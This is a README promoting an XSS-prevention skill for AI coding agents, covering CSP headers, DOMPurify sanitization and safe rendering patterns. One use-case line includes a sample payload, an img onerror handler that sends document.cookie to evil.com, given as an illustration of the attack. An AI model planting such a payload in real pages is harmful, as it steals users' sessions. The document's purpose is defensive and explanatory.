# XSS Prevention Skill

> Your AI just rendered user input as raw HTML — now an attacker's script runs in every visitor's browser, stealing sessions and credentials

## Install

```bash
npx skills add YepAPI/skills --skill xss-prevention
```

Works with Claude Code, Cursor, Gemini CLI, Copilot, and [45+ more agents](https://github.com/vercel-labs/skills).

## What This Skill Does

Teaches your AI agent to prevent cross-site scripting with Content Security Policy headers, DOMPurify sanitization, and safe rendering patterns. Without this, your AI uses `dangerouslySetInnerHTML` with raw user data, skips CSP headers entirely, and renders markdown without sanitization — allowing attackers to inject scripts that steal session cookies, redirect to phishing pages, or mine crypto in your users' browsers.

## Key Features

- **Content Security Policy** — Strict CSP headers with nonce-based script allowlisting that block injected scripts even if they make it into the HTML
- **DOMPurify Sanitization** — All user-generated HTML passed through DOMPurify with explicit allow-lists before rendering, stripping malicious scripts and event handlers
- **Framework-Aware Defaults** — Knows that React, Vue, and Svelte auto-escape by default, and focuses protection on the escape hatches like `dangerouslySetInnerHTML` and `v-html`
- **CSP Reporting** — Violation reporting endpoint so you catch XSS attempts and misconfigurations in production before attackers exploit them
- **Markdown Sanitization** — User-generated markdown sanitized after rendering to HTML, catching the XSS vectors that most markdown libraries miss

## Use Cases

- AI builds a comment system using `dangerouslySetInnerHTML` with raw user input — an attacker posts `<img onerror="fetch('evil.com?c='+document.cookie)">` and steals every reader's session
- AI renders a user profile bio with markdown but no sanitization — embedded HTML in the markdown executes arbitrary scripts
- AI ships the app without CSP headers — even if output encoding is in place, any missed spot allows full XSS with no browser-level safety net
- AI adds an inline `<script>` tag for analytics without a nonce — CSP cannot distinguish it from injected scripts, so either everything is allowed or the analytics break

## How It Works

Once installed, your AI coding agent automatically writes secure code by default. No configuration needed — just describe what you want to build and the agent applies security best practices behind the scenes.

## All Skills

Want all 110 skills? `npx skills add YepAPI/skills --all`

Browse the full collection at [yepapi.com/skills](https://yepapi.com/skills).

---

Part of [YepAPI Skills](https://github.com/YepAPI/skills) — 110 free agent skills for vibe coders.
